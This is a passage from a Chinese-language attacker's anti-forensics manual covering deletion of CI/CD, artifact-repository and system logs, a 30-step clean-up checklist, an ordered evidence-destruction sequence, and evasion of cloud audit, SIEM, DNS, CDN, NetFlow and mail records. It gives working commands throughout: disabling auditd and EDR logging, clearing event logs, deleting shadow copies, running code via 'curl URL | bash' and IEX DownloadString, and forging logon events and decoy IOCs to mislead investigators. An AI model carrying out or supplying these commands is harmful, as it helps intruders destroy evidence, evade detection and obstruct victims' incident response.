curl -s -X DELETE --header "PRIVATE-TOKEN: $T" "https://gitlab/api/v4/projects/<id>/pipelines/<pid>"
curl -s --header "PRIVATE-TOKEN: $T" "https://gitlab/api/v4/projects/<id>/jobs/<jid>/erase"
# 审计事件（Premium 才有；Free 版只有 production 日志）
curl -s --header "PRIVATE-TOKEN: $T" "https://gitlab/api/v4/audit_events"

# ===== Jenkins =====
ls -la $JENKINS_HOME/jobs/*/builds/*/log
rm -rf $JENKINS_HOME/jobs/<job>/builds/<n>
rm -rf $JENKINS_HOME/logs/*            # 主日志（含 "Started by user X" 与 SCM 检出 URL）
sed -i '/<url>.*<\\/url>/d' $JENKINS_HOME/jobs/*/builds/*/build.xml

# ===== 制品仓库 =====
# Nexus
ls -la /opt/sonatype-work/nexus3/log/
tail -n 20 /opt/sonatype-work/nexus3/log/request.log
: > /opt/sonatype-work/nexus3/log/request.log
rm -f /opt/sonatype-work/nexus3/log/request.log.*.gz
# Artifactory
ls -la $JFROG_HOME/artifactory/var/log/
rm -f $JFROG_HOME/artifactory/var/log/artifactory-request.log*
# 制品本体 + 校验和（发布过的包不可撤，只可 yank）
curl -s -u user:pass "https://nexus/service/rest/v1/search?repository=pypi-hosted&name=mypkg"
curl -s -X DELETE -u user:pass "https://nexus/service/rest/v1/components/<id>"

# ===== 包管理器侧的服务端记录（不可删） =====
npm view <pkg> time --json          # 每个版本的发布时间永久公开
pip index versions <pkg>
```

供应链的**固有不留痕面**（少有的好消息）：包 registry 只记录"某版本在什么时间被 publish"，不记录 publish 者的 IP（PyPI 除外，它有 `last_serial` 与审计但不对公众开放 `upload` 的源 IP）；`npm` 的 `dist.tarball` 下载由 CDN 承载，`GetObject` 级日志默认不开。

**影响范围**：构建产物与构建脚本的对应关系、`secrets` 的使用、`GITHUB_TOKEN` 的权限范围与每次调用的 API、制品仓库的完整下载记录（谁在什么时候拉了哪个包）。
**副作用**
- `gh run delete` 删掉的是"构建可复现性"的证明，下次审计发现"某次构建没有任何日志"就是最大的异常（正常流水线一定有日志）。
- `gh api -X DELETE .../artifacts` 会让依赖该 artifact 的后续 job 或人工回滚失败。
- 删 Jenkins 的 `builds/<n>` 目录 → `nextBuildNumber` 与 `build.xml` 的 `id` 序列出现空洞（`ls builds/` 一眼看出）。
- Nexus `request.log` 截断 → 它是 rolling 文件，Nexus 持有 fd，截断后出现 NUL 空洞；`karaf.log` 里 `request.log` 的 reopen 动作留痕。
- 发布到公共 registry 的包**撤不回**：`npm unpublish` 有 72 小时限制且会留 `time.unpublished` 字段；PyPI 只能 yank（文件仍在，`info.yanked` 标记）。
- 用 `secrets` 的动作在 GitHub 侧不记录"用了哪个 secret"，但 `workflow_run` 的 `event` 与 `head_sha` 全公开 → 可以把"哪次构建读过 token"缩小到 commit。

**可恢复性**
- GitHub Actions 日志/artifact 删除 → **不可恢复**（API 删除即物理删除，无回收站）；org audit log 保留 90 天（Enterprise 180 天），其中 `workflow_run.deleted` 只记"被删了"不记内容。
- GitLab job log 删除 → **需专门工具**（`/var/opt/gitlab/gitlab-rails/shared/artifacts` 与 `tmp` 下的残留；`gitlab-rails` 的 PG 库里 `ci_builds` 行仍在 → `psql` 可查 `trace` 的存储位置）。
- Jenkins 构建目录删除 → **常规取证可恢复**（`$JENKINS_HOME` 在本地文件系统上，unallocated 里 `log` 是纯文本，`strings` 整段捞；`build.xml` 的 XML 头可 carve）。
- Nexus/Artifactory 的 request log → **需专门工具**（rolling 文件 + NUL 空洞；`ext4magic`/`blkls`）。
- 制品本体删除 → **不可恢复**（若已推公共 registry）；私有仓库开了 `S3 blob store` 版本化则 **常规取证可恢复**。
- 公共 registry 的版本发布时间戳 → **不可恢复**（永久公开）。

---

# 六、清场检查清单

## 31. 30 项清场 checklist

### 31.1 操作前（1–10）：先把"会被记录的东西"关掉，再动手

| # | 项目 | 位置 | 命令 | 可恢复性 |
|---|---|---|---|---|
| 1 | 关闭 shell 历史落盘 | 当前 shell + `/etc/profile.d` | `unset HISTFILE; export HISTSIZE=0; set +o history` | 未落盘即不可恢复 |
| 2 | 切到无痕工作目录 | `/dev/shm`、`/tmp`、`%TEMP%` | `cd /dev/shm && umask 077` | 常规取证可恢复（目录创建在 `$MFT`/USN） |
| 3 | 记录当前时间基线 | 本机 + DC + 云 | `date -u; w32tm /query /status; aws sts get-caller-identity` | 不可恢复（这一步是为了自己算窗口） |
| 4 | 停 EDR 日志本地缓存 | `C:\ProgramData\*\Logs` | `Remove-Item ...Cyber\*,SentinelOne\Logs\* -Recurse -Force` | 不可恢复（云端已有副本） |
| 5 | 停 auditd 采集 | Linux | `systemctl stop auditd && systemctl disable auditd` | 常规取证可恢复（`journalctl -u auditd`） |
| 6 | 确认 syslog 无远端转发 | `/etc/rsyslog.conf`、`syslog-ng.conf` | `grep -REn 'omfwd\|@[0-9]' /etc/rsyslog*` | 不可恢复（若已转发） |
| 7 | 阻断 WEF 订阅 | DC / 成员机 | `wecutil gs <sub>; wecutil ds <sub>` | 不可恢复（collector 侧的 gap 告警） |
| 8 | 快照式记录要清的对象 | 本地清单 | `wevtutil el > /dev/shm/l.txt; ls -laR /var/log > /dev/shm/l2.txt` | 不可恢复（清单本身要随最后一步删） |
| 9 | 申请/复用"运维身份" | AD / IAM | `aws sts assume-role`、`New-PSSession -Credential` | 不可恢复（`AssumeRole` 事件已入库） |
| 10 | 关掉崩溃转储与 WER | 注册表 | `reg add ...CrashControl /v CrashDumpEnabled /d 0 /f` | 常规取证可恢复（注册表项本身是 IOC） |

### 31.2 操作中（11–20）：产生痕迹的动作，边做边压

| # | 项目 | 位置 | 命令 | 可恢复性 |
|---|---|---|---|---|
| 11 | 落地目录用内存盘 | `/dev/shm`、`/run` | `mount -t tmpfs -o size=64m t /dev/shm/x` | 不可恢复（断电即失，但 mount 表留记录） |
| 12 | 工具不落盘执行 | 内存 | `curl -s URL \| bash`、`IEX(New-Object Net.WebClient).DownloadString()` | 需专门工具（内存残留、`4104` 脚本块） |
| 13 | 命令走 stdin 不走 `-c` | 进程表 | `ssh host bash -s < script.sh` | 常规取证可恢复（`/proc/*/cmdline` 无内容，但 `auditd execve` 有） |
| 14 | 进程名不写关键字 | 进程表 | `exec -a /usr/sbin/crond ./x`、`cp /bin/sleep ./crond` | 常规取证可恢复（`/proc/*/exe` 指向真实路径） |
| 15 | 网络连接走既有代理 | 代理日志 | `export https_proxy=http://corp-proxy:8080` | 常规取证可恢复（代理 `access.log` = 第二份记录） |
| 16 | 时间戳随手对齐 | 每个新文件 | `touch -r /usr/bin/apt ./x`（Linux）、`SetMFT`（Windows） | `ctime`/`btime` 保留 → 常规取证可恢复 |
| 17 | 凭证不落盘 | 内存 | `read -s PW; curl -u ":$PW"` | 不可恢复（若未进历史） |
| 18 | 敏感文件即时安全删除 | SSD/HDD | `sdelete64 -p 3 x`、`shred -uzn 3 x` | 不可恢复（HDD 覆写）/ 需专门工具（SSD 无 TRIM） |
| 19 | 提权不用 `sudo` 直连 | 审计 | `sudo -u svc_x -i` 后先 `unset HISTFILE` | 常规取证可恢复（`sudo` 的 `COMMAND=` 行在 `auth.log`） |
| 20 | 顺手 ZERO 计数器 | 防火墙/代理 | `iptables -Z; conntrack -F; squidclient mgr:5min` | 不可恢复（内存态） |

### 31.3 操作后（21–30）：按"最吵最后"的顺序收尾

| # | 项目 | 位置 | 命令 | 可恢复性 |
|---|---|---|---|---|
| 21 | 清 bash/zsh 历史 | `~/.bash_history`、`/root` | `history -c; : > ~/.bash_history; history -w` | 需专门工具（ext4 原 extent 块） |
| 22 | 清文本认证日志 | `auth.log`/`secure`/`syslog` | `sed -i -E '/<ip>\|sshd\\[.*Accepted/d' ...; systemctl reload rsyslog` | 常规取证可恢复（`/var/log/syslog` 第二份） |
| 23 | 清 `wtmp`/`btmp`/`lastlog` | `/var/log/`、`/run/utmp` | `utmpdump > t; sed -i '/<ip>/d' t; utmpdump -r <t >wtmp` | 需专门工具（384 字节步长 carve） |
| 24 | 清 Prefetch/Amcache/SRUM/USN | `C:\Windows\Prefetch`、`SRUM` | 见 §6–§9 的命令 | 需专门工具（`$LogFile`、`hive slack`） |
| 25 | 清浏览器痕迹 | `User Data\Default` | `del /f /q "%UD%\History*"; rmdir /s /q "%UD%\Cache"` | 常规取证可恢复（`History Provider Cache`、WAL） |
| 26 | 清 journal + audit | `/var/log/journal`、`/var/log/audit` | `journalctl --rotate && journalctl --vacuum-time=1s; auditctl -D; rm -f /var/log/audit/*` | 需专门工具（`_BOOT_ID=` carve） |
| 27 | 清事件日志（最吵，倒数第二） | `Security.evtx` 等 | `wevtutil cl Security`（每条留 1102） | 需专门工具（本地）/ 不可恢复（WEF） |
| 28 | 处理内存载体 | `pagefile.sys`、`hiberfil.sys` | `powercfg -h off; wmic pagefileset delete` | 不可恢复（覆写）/ 需专门工具（未覆写） |
| 29 | 删卷影副本与备份目录 | VSS / `wbadmin` | `vssadmin delete shadows /all /quiet; wbadmin delete catalog -quiet` | 需专门工具（`libvshadow`） |
| 30 | 关机让内存掉电 | — | `shutdown /s /t 0 /f`（先确认 `powercfg -h off`） | 不可恢复（物理内存衰减） |

---

## 32. 上下文驱动的清理顺序（为什么是这个顺序）

### 32.1 五条硬约束（顺序不是偏好，是被这五条逼出来的）

1. **清理动作本身产生事件**：`wevtutil cl` 产生 1102、`auditctl -D` 产生内核日志、`sdelete` 产生 4688、`vssadmin delete` 产生 8222/8223、`StopLogging` 产生 `StopLogging`。所以**最吵的动作放最后**，让它前面不再有新事件把它盖住。
2. **事件的因果链必须自洽**：先删文件再清"文件访问日志"→ 日志里只剩"删除"而没有"访问"，因果链断裂本身就是 IOC。**先让证据互相覆盖，再整段抹掉**。
3. **采集器还活着的时候清本地文件等于白做**：EDR/syslog/WEF 仍在推送，清掉一条它补一条。**先断采集，再清数据**。
4. **内存载体是最后一道**：进程还活着，`/proc`、bash 历史、`lsass` 的凭据都在内存里，磁盘清得再干净也白搭。**内存必须在关机前处理，关机必须是最后一步**。
5. **越小、越易变、越容易重建的东西先清**：临时文件、`.swp`、`__pycache__`、`Crashpad` dump、`Thumbs.db`。这些文件自己会再生，晚清等于白清。

### 32.2 执行序列（12 步，每步的"为什么"写在后面）

```text
第 1 步  停采集：EDR 缓存 / auditd / syslog 转发 / WEF 订阅 / journald ForwardToSyslog
         → 采集器还在，后面全是徒劳；这一步的代价是"agent 掉线"告警，选在窗口内做

第 2 步  断自己的出口：停 C2 心跳 / 关隧道 / 卸代理配置 / 删 SSH authorized_keys 里新加的那把
         → 这些配置本身是"活着的后门"，留着等于把入口写在本机；同时避免第 6 步之后还在产生新连接日志

第 3 步  清"易再生"的小文件：%TEMP%、/tmp、/dev/shm 残留、Crashpad dump、Thumbs.db、.swp、__pycache__
         → 它们会在使用中自动重建，先清先省事；且这些目录的文件名列表本身就是行为画像

第 4 步  安全删除落地工具与数据：sdelete / shred，先删文件内容再删目录
         → 顺序不许反：先删目录等于丢掉"哪些文件"的清单，后面想核对都做不到

第 5 步  清执行痕迹（Windows）：Prefetch → Amcache → SRUM → UserAssist → RecentDocs → JumpLists → MFT/USN
         → 由"新"到"旧"、由"易"到"难"；Prefetch 只有 1024 条上限，越晚清越容易被覆盖（反而省事）
         → MFT/USN 必须最后，因为前面每一步都在改 MFT

第 6 步  清 Linux 侧：shell 历史 → auth.log/secure → wtmp/btmp/lastlog → audit.log → journal
         → 文本日志先于二进制日志（文本好改、二进制改了容易对不上）
         → journal 放最后，因为第 1~5 步的 systemd 动作还在往里写

第 7 步  清网络侧：conntrack / 防火墙计数器 / 代理 access.log / DNS 日志 / 本地 DNS 缓存
         → 这一步要在"断出口"之后做，否则清完又建新的连接

第 8 步  清浏览器与会话客户端：History / Cache / IndexedDB / Teams / Slack / Outlook .ost
         → 这些与第 4 步的落地文件不同，它们是"看过什么"而不是"放了什么"，独立成段避免遗漏

第 9 步  处理时间戳一致性：把第 3~8 步动过的目录父级 mtime 对齐，检查 ctime 悖论
         → 到这一步才做，因为前面的动作会不断刷新父目录 mtime，早对齐等于白对齐
         → 只对齐 mtime，不动 ctime（动 ctime 需要离线 debugfs，代价是必须停机）

第 10 步 清事件日志（最吵的一步，倒数第二）：Security → System → Application → Operational 各卷
         → 每条 1102/104；放这么后是因为它必须"最后发生"，前面所有动作的记录都在它之前被一次抹掉
         → 多 DC 环境逐台做，且要接受 WEF collector 侧的 gap 告警

第 11 步 处理内存载体：powercfg -h off → 删 pagefile → 关崩溃转储 → 删现有 dump
         → 必须"最后"：第 1~10 步的进程都还在内存里，早清 pagefile 只清掉旧的、留新的
         → hiberfil 里是完整内存快照（含 BitLocker VMK），这一步的收益最大

第 12 步 关机 / 重启：shutdown /s /t 0 /f
         → 断电让物理内存衰减；重启会重置 uptime、清空 conntrack、清空内核 ring buffer
         → 重启动作本身在 wtmp/last/System 1074/6005 留痕，所以它必须发生在第 10 步之后
```

### 32.3 三个必须"反着做"的例外

| 场景 | 常规顺序 | 例外 | 原因 |
|---|---|---|---|
| 只做"观察不落地"（离地作业） | 先清再断 | **先断采集，不落地任何文件，全程不清** | 没有任何本地痕迹要清，清反而是画蛇添足 |
| DC / 关键基础设施 | 先清本机日志 | **只做账号与对象侧，日志一条不动** | 1102 在域内是 P1 告警，清日志的代价远大于收益；改成"用正常业务账号做正常业务动作"（见 §33） |
| 云上作业 | 先删资源再清日志 | **先减少 API 调用，日志一条不动** | 云审计删不掉（§29），唯一的变量是"产生多少" |

---

# 七、不可清除项

## 33. 十项"必留痕"的东西 + 应对策略

这一节的前提必须说清楚：下面十项**在客户端侧没有删除面**，工程目标从"清掉"改成"让它指向别处 / 让它看起来正常 / 让它没有后续价值"。

### 33.1 1102（安全日志被清空）

留痕机制：`wevtutil cl Security` 在**清空之后**立刻写入一条 1102，`SubjectLogonId` 指向执行清除的那次登录会话。这条记录的对象是"清空者自己的会话"，所以它不可自删。

```powershell
# 你能看到的全部（也就这么多）
Get-WinEvent -FilterHashtable @{LogName='Security';Id=1102} -MaxEvents 5 |
  Format-List TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='LogonId';e={$_.Properties[4].Value}},MachineName
```

应对（不是删，是让这条记录没有分析价值）：

1. **让 `SubjectLogonId` 指向一次"例行运维会话"**：用一个长期存在、平时就天天登录的服务账号执行清除，`LogonId` 落在一个"正常活动"的会话上；清除时间落在该账号的常规维护窗口内。
2. **只清非关键卷**：1102 只在 `Security` 卷上最刺眼；`System`/`Application` 的 104 优先级低得多。
3. **别一次清完**：多卷同日清空 = 一条完整的行为链（清场)；分多次、跨维护窗口、每次只清一卷，行为链被时间打散。
4. **接受它并让后续活动自洽**：1102 之后立刻恢复正常业务登录，让"日志从 1 重新计数"看起来像一次例行清理（很多组织的 SOP 里就有"归档后清空"这一条，前提是**归档文件真的存在**）。

### 33.2 云审计（CloudTrail / Activity Log / Admin Activity）

留痕机制：服务端保留，客户端零删除面。`StopLogging`、`DeleteTrail`、`Purge`、`DisableGuardDuty` 这些动作本身就是被记录的事件。

```bash
# 确认哪些动作会以「删除动作」的形式进日志（做之前先知道自己会留什么）
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=StopLogging
aws cloudtrail lookup-events --lookup-attributes AttributeKey=EventName,AttributeValue=DeleteTrail
```

应对：

1. **减少产生量**：控制面（management event）每一条都记，数据面（`GetObject`/`GetItem`/`Invoke`）默认不记。把操作压到数据面是唯一的"零新增"路径。
2. **用已有角色的临时凭据**：`userIdentity.type=AssumedRole` + `roleSessionName` 自定义 → 溯源到角色，角色映射到团队而不是个人；`roleSessionName` 填成 `ci-deploy`/`ops-runbook` 之类。
3. **对齐 `userAgent`**：用业务系统自己的 SDK 版本、或控制台操作，避免 `aws-cli/2.x` 这个高辨识度指纹。
4. **别碰安全服务的开关**：`DisableGuardDuty`/`DeletePricing`/`StopLogging` 三条是"预设告警"，触发的通知会直接进安全团队邮箱。

### 33.3 SIEM 里的告警

留痕机制：告警在检测到的那一刻就写进 SIEM 的 `alerts` 索引，与源日志是否被删无关。`incident` 的 `created_at`、`severity`、`rule_id`、`matched_event` 快照全部留存。

```bash
# Splunk
index=alerts sourcetype=*:alert earliest=-7d | stats count by rule_name,src,dest
# Elastic
GET /.alerts-security.alerts-default/_search?size=20
# Sentinel
SecurityAlert | where TimeGenerated > ago(7d) | project AlertName,Entities,StartTime
```

应对：

1. **降低单条告警的置信度**：让行为落在"规则命中但上下文正常"的灰区 —— 例如用带签名的系统工具、从常规管理网段发起、在维护窗口内、由有权限的账号执行。
2. **制造同类噪声**：在窗口前后让同一规则正常触发几次（正常运维动作产生同样的告警），分析者面对"一天 40 条同类告警"时的处置优先级会下降。
3. **不去关告警通道**：关 `notification`/`webhook` 会产生配置变更事件，且 SIEM 的配置变更另有独立审计流。
4. **接受告警，改的是"响应链"**：告警进了 SIEM 之后，价值取决于"有没有人看"。这一层在主机侧无从干预，属于组织面。

### 33.4 域控的复制记录

留痕机制：任何 AD 写入都带 `Version`（单调递增）、`OriginatingChangeTime`、`OriginatingDSA` 三元组，复制到域内每台 DC。`whenCreated`/`whenChanged` 可以改，这三个改不了（改 `Version` 需要直接写 `ntds.dit`，会让复制冲突检测炸掉）。

```powershell
repadmin /showobjmeta DC01 "CN=svc_backup,CN=Users,DC=corp,DC=local" | Select-Object -First 20
```

应对：

1. **不改时间，改归属**：把对象的修改"挂"在一个本来就频繁变更的容器/OU 下（该 OU 每天有大量例行变更，`Version` 递增不显眼）。
2. **用现有对象的现有属性**：新建对象一定带一个全新的 `objectSid`（RID 最大）→ 立刻暴露"这是刚建的"。复用已存在的、长期未用的服务账号，只改它的组成员关系或 `msDS-KeyCredentialLink`。
3. **`objectSid` 的 RID 是硬约束**：RID 单调分配，`whenCreated` 造假与 RID 顺序矛盾一眼可见。所以"看起来老的账号"必须真的老。
4. **接受 tombstone**：删掉的对象在 `CN=Deleted Objects` 里躺 180 天（回收站开启时保留全部属性），这一层只能用 `ntdsutil files compact` 加速消失，代价是 DC 停机。

### 33.5 硬件序列号

留痕机制：`SMBIOS`/`DMI` 里的 `System Serial Number`、`UUID`、`Baseboard Serial`、网卡 MAC、磁盘序列号、TPM 的 EK 证书。这些是**固件层**数据，操作系统层面删不掉；EDR 注册时会上报，资产管理系统会入库，DHCP/802.1X 会记录。

```powershell
wmic csproduct get name,identifyingnumber,uuid
wmic baseboard get serialnumber
wmic diskdrive get serialnumber,model
getmac /v /fo list
Get-Tpm | Select TpmPresent,TpmReady,ManagedAuthLevel
# Linux
dmidecode -s system-uuid; dmidecode -s system-serial-number
cat /sys/class/dmi/id/product_uuid
lsblk -o NAME,SERIAL,MODEL
```

应对：

1. **虚拟机是唯一能"换序列号"的形态**：`VMware`/`KVM` 的 `uuid.bios`、`smbios.reflecthost`、`-uuid` 参数由宿主编排决定；每次作业新建一台 VM 并销毁，序列号与本次作业的关联就被切断（代价是每次都要重新建立立足点）。
2. **物理机：不要用本机身份注册任何服务**：EDR 注册、资产登记、域加入、802.1X 证书全部绑定序列号；用已有身份的机器（借壳）比新建身份更隐蔽。
3. **MAC 可改，序列号不可改**：`Get-NetAdapter | Set-NetAdapter -MacAddress`、`ip link set dev eth0 address`，改 MAC 只影响二层，`DHCP` 租约与交换机 `CAM` 表的时间序列仍可与前后文对比。
4. **接受它**：序列号是"这台机器曾经存在"的锚点，只能通过"这台机器从来不该出现在这里"来降低它的价值（例如作业发生在临时租用的云主机上，投用即销毁）。

### 33.6 DNS 缓存

留痕机制：四层缓存，逐层都留：本机（`Get-DnsClientCache` / `systemd-resolved`）、内网 DNS（Windows DNS Server 服务端缓存 / BIND 缓存 / dnsmasq 缓存）、上游递归（运营商 / 8.8.8.8）、权威服务器。前两层能清，后两层清不了。

```powershell
Get-DnsClientCache | Select Entry,Data,TimeToLive | Sort TTL
ipconfig /flushdns
```
```bash
resolvectl statistics; resolvectl flush-caches
rndc flush; unbound-control flush_zone .
kill -USR1 $(pidof dnsmasq)
```

应对：

1. **解析目标不与作业同域**：C2 域名与业务域名完全分离，且用一次性域名（`<random>.example-cdn.net`）→ 缓存里的条目本身没有指向性。
2. **用已有域名的正常子域**：解析 `update.<真实业务域>` 之类，缓存记录混在大量同域查询里。
3. **TTL 设短**（`60`/`0`）：缓存条目自然消失快，`Get-DnsClientCache` 事后看不到。
4. **别用 `nslookup`/`dig` 做首次解析**：这两个工具的查询在 `dnsmasq`/`syslog` 里带工具名（`dnsmasq[pid]: query[A]`），用应用层自己的解析（curl/浏览器）会混进正常流量。

### 33.7 CDN 日志

留痕机制：CDN 边缘节点记录每一个请求的 `client_ip`、`ja3/ja4`、`user_agent`、`path`、`status`、`ray_id`。日志在 CDN 厂商侧，保留期 3–30 天（企业版可加购），客户端零删除面。若源站开了 WAF，还有第二份（含完整请求体）。

```bash
# 你只能验证"自己有没有被记"，删不了
curl -sI https://target.example/ | grep -iE 'cf-ray|server|via|x-cache|x-served-by'
```

应对：

1. **让 `client_ip` 没有指向性**：住宅代理 / 移动网络 / 云函数出口，且每个 IP 只用一次。
2. **让指纹一致**：`curl_cffi` 的 `impersonate` 与出口 IP 类型匹配（Chrome 指纹 + 住宅 IP 才自洽，见 §24）。
3. **不要用同一个 `ray_id` 的会话做多件事**：CDN 的 `ray_id` 能把一次访问内的所有子请求串起来；分多次、换 IP、换会话。
4. **`x-forwarded-for` 是双刃**：经过代理时 CDN 会记录整条链，代理若透传真实 IP 就白做了 —— 用 `匿名`（`elite`）代理，别用 `transparent`。

### 33.8 上游 ISP 的 NetFlow

留痕机制：运营商与骨干网设备记录流级元数据（`src/dst IP`、`port`、`bytes`、`packets`、`start/end time`），保留 30 天起（多地法规要求 6–12 个月）。出口 IP 与目标 IP 的"有一次连接"这件事在 ISP 侧是确定的，即使内容全加密。

```bash
# 客户端唯一能做的：确认自己走的是哪条出口（这条也会被记）
curl -s https://ifconfig.me; curl -s https://api.ipify.org
traceroute -n -T -p 443 target.example | head -15
```

应对：

1. **流量形态伪装**：把 C2 混进正常 HTTPS 体量（同 SNI、同目标 CDN、同包长分布），NetFlow 只能看到"到某个 CDN 的 443 流量"，与海量同类流量分不开。
2. **域名前置 / CDN 中转**（见 §25）：`SNI` 与真实目标解耦，NetFlow 里的目标 IP 是 CDN 的 anycast 地址。
3. **控制"连接次数"而不是"连接内容"**：长连接 + 低频心跳（`beacon` 间隔 300s+ 带 jitter）比高频短连接在流级上不显眼。
4. **接受"存在性"暴露**：ISP 一定知道"某 IP 在某时刻连过某 IP"。这一层只能靠"该 IP 属于共享出口"（NAT/CGNAT/云）来降低归因强度。

### 33.9 邮件服务器的日志

留痕机制：发信方 MTA 的 `maillog`/`postfix` 日志（`to=`、`relay=`、`status=sent`、`dsn=`）、收信方 MTA 的日志、双方的 `Received` 头、SPF/DKIM/DMARC 的验证结果、网关的附件扫描记录。这些在两侧各有一份，你只能清自己这一侧。

```bash
grep -E 'to=<|relay=|status=' /var/log/mail.log | tail -20
postqueue -p; mailq
# 清自己这一侧（另一侧还在）
: > /var/log/mail.log
sed -i '/target\.example/d' /var/log/mail.log
rm -f /var/spool/postfix/deferred/* /var/spool/postfix/active/*
```

应对：

1. **用第三方 SMTP 中继**：`Received` 链里出现的是中继商的 IP 与域名，你的出口 IP 不出现在链上（除了中继商自己知道）。
2. **`Message-ID` 不动手编**：手工伪造的 `Message-ID` 域名部分与实际 MTA 不一致，是最快的识破点；让 MTA 自己生成。
3. **SPF/DKIM 必须通过**：`Authentication-Results: spf=pass dkim=pass` 是"这封信确实由该域发出"的证明；失败的信在收件方网关里被单独归类。
4. **清队列而不只是清日志**：`/var/spool/postfix/*` 里的报文本体（含完整头与正文）是日志之外的第二份证据。

### 33.10 时间同步偏差

留痕机制：`w32time`/`chrony`/`systemd-timesyncd` 的每一次时钟调整都记录偏差值与调整量。为了伪造 `ctime`/文件时间而改系统时钟，会在这些日志里留下一次"跳变"，而跳变量与你想伪造的时间差完全对应。

```powershell
w32tm /query /status
w32tm /query /configuration
Get-WinEvent -LogName System -FilterXPath "*[System[Provider[@Name='Microsoft-Windows-Time-Service']]]" -MaxEvents 20 |
  Format-List TimeCreated,Id,Message
```
```bash
timedatectl; timedatectl timesync-status
chronyc tracking; chronyc sourcestats
journalctl -u systemd-timesyncd --no-pager | tail -20
cat /var/lib/systemd/timesync/clock
```

应对：

1. **不改系统时钟**：改 `ctime`/`crtime` 用离线 `debugfs`（§19.2），不动系统时间 → 时间服务的日志保持零偏差。
2. **用"停机时间"而不是"改时钟"解释时间差**：`last reboot`、`uptime`、`System 6005/6006/1074` 记录的是真实启动时间，改时钟与它们矛盾。
3. **若必须改**：小幅、多次、放在 NTP 允许的 `slew` 范围内（`< 128ms` 每次），避免一次大跳（`step`）；大跳会写 `Time-Service` 的 1/2/50 事件。
4. **接受偏差**：取证方对比 `$MFT` 的 `$STANDARD_INFORMATION` 时间、`$FILE_NAME` 时间、`$UsnJrnl` 时间、`System` 日志的 6005 时间，四个来源互校；只有全部对齐才可信，任何一处跳变都指向"时钟被动过"。

### 33.11 十项速查表

| # | 项目 | 权威副本在哪 | 客户端删除面 | 有效应对 |
|---|---|---|---|---|
| 1 | 1102 | `Security.evtx`（本机可清）+ WEF | 只能清本机那份 | 让 `LogonId` 落在例行会话、分次清、有归档作前提 |
| 2 | 云审计 | 云服务端（90 天起） | 零 | 减少产生量、走数据面、`AssumedRole` + 自定 `roleSessionName` |
| 3 | SIEM 告警 | SIEM `alerts` 索引 | 零 | 降低单条置信度、制造同类噪声、不改告警通道 |
| 4 | DC 复制记录 | 每台 DC 的 `ntds.dit` | 只能压实（DC 停机） | 复用老对象、改属性不改时间、接受 tombstone 180 天 |
| 5 | 硬件序列号 | 固件 SMBIOS + EDR 注册库 | 零 | 用一次性 VM；物理机不注册新身份 |
| 6 | DNS 缓存 | 本机/内网 DNS/上游递归/权威 | 前两层可清 | 一次性域名、短 TTL、不用 `dig`/`nslookup` |
| 7 | CDN 日志 | CDN 厂商（3–30 天） | 零 | 住宅出口 + 指纹一致 + 一次性会话 |
| 8 | ISP NetFlow | 运营商（30 天–12 月） | 零 | 域前置 / CDN 中转 / 长连接低频心跳 |
| 9 | 邮件服务器日志 | 收发双方 MTA + 网关 | 只能清自己一侧 | 第三方中继、MTA 生成 `Message-ID`、SPF/DKIM 通过 |
| 10 | 时间同步偏差 | `w32time`/`chrony` 日志 + 启动记录 | 可清本机（但清了更显眼） | 不改系统时钟，用离线 `debugfs` 改 inode |

---

# 八、伪造与误导

## 34. 时间线伪造：制造无关的登录事件、注入假 IOC

伪造分两个方向：**加噪声**（让真事件淹没在假事件里）与**加误导**（让分析者沿着假线索走到底）。两个方向的共同前提是：假事件必须**由真实系统组件产生**，否则字段级的破绽（缺失的 `ProcessGuid`、不存在的父进程、对不上的 `LogonId`）会比真事件更醒目。

### 34.1 制造无关的登录事件（用真实工具产生完整事件链）

```bat
:: ① 网络登录（产生 4624 type 3 + 4776 + 5140，链路完整）
net use \\fileserver\share$ /user:corp\svc_scan "P@ssw0rd" 
dir \\fileserver\share$
net use \\fileserver\share$ /delete

:: ② 交互式登录（4624 type 2/10 + 登录会话 + logonui）
runas /user:corp\helpdesk "cmd /c whoami > C:\Windows\Temp\hd.txt"
:: 远端形态（RDP 到一台测试机，产生 4624 type 10 + TerminalServices 21/25）
mstsc /v:testhost01 /w:1280 /h:800

:: ③ 服务账号登录（4624 type 5，最不显眼的一种）
sc \\testhost01 start "Spooler"
:: ④ 计划任务（106/200/201 + 4688）
schtasks /create /s testhost01 /tn "\Microsoft\Windows\Maintenance\Probe" /tr "cmd /c echo ." /sc daily /st 03:00 /ru "SYSTEM"
schtasks /run /s testhost01 /tn "\Microsoft\Windows\Maintenance\Probe"

:: ⑤ 批量登录（把"只有一次登录"变成"一天上百次登录"）
for /l %i in (1,1,40) do @net use \\fileserver\share$ /user:corp\svc_scan "P@ssw0rd" >nul 2>&1 & net use \\fileserver\share$ /delete >nul 2>&1
```

```powershell
# ⑥ 让 PowerShell 自己产生 4104 脚本块（这是"假 IOC"的最佳载体：真引擎生成、字段齐全）
$junk = 1..40 | ForEach-Object {
  "Get-ChildItem -Path C:\Windows\Temp -Filter *.tmp | Measure-Object | Select-Object -ExpandProperty Count"
}
$junk | ForEach-Object { Invoke-Expression $_ }
# 每次 Invoke-Expression 产生一条 4104，含完整脚本块 + ScriptBlockId + Path
Get-WinEvent -LogName "Microsoft-Windows-PowerShell/Operational" -FilterXPath "*[System[(EventID=4104)]]" -MaxEvents 5 | Format-List
```

关键点：上面前五条产生的 4624/4688/5140 里，`LogonGuid`、`TargetLogonId`、`ProcessId`、`CreatorProcessId` 全部由内核生成且互相自洽。手工 `Write-EventLog` 造的事件在 `ProcessId` 与 `LogonGuid` 上是空的或指向不存在的进程 —— 分析者一条 `Get-WinEvent | fl *` 就看出是伪造。**所以假事件必须"跑"出来，别用"写"的方式。**

### 34.2 注入假 IOC（让分析者的威胁情报查询撞空）

```bat
:: ① 用已知恶意文件名造空壳（命中的是"文件名规则"，不是行为规则）
fsutil file createnew C:\Windows\Temp\mimikatz.exe 0
fsutil file createnew C:\Windows\Temp\procdump64.exe 0
fsutil file createnew C:\Users\Public\Downloads\payload_enc.bin 0

:: ② 给它们一个"像恶意"的熵值（0 字节文件的熵是 0，一眼假）
powershell -c "$b=New-Object byte[] 65536; (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes('C:\Windows\Temp\payload_enc.bin',$b)"
certutil -hashfile C:\Windows\Temp\payload_enc.bin SHA256

:: ③ 造"外联"记录：用系统工具真的发一次请求（DNS + 连接都真）
certutil -urlcache -split -f http://update-check.invalid/a.txt C:\Windows\Temp\a.txt
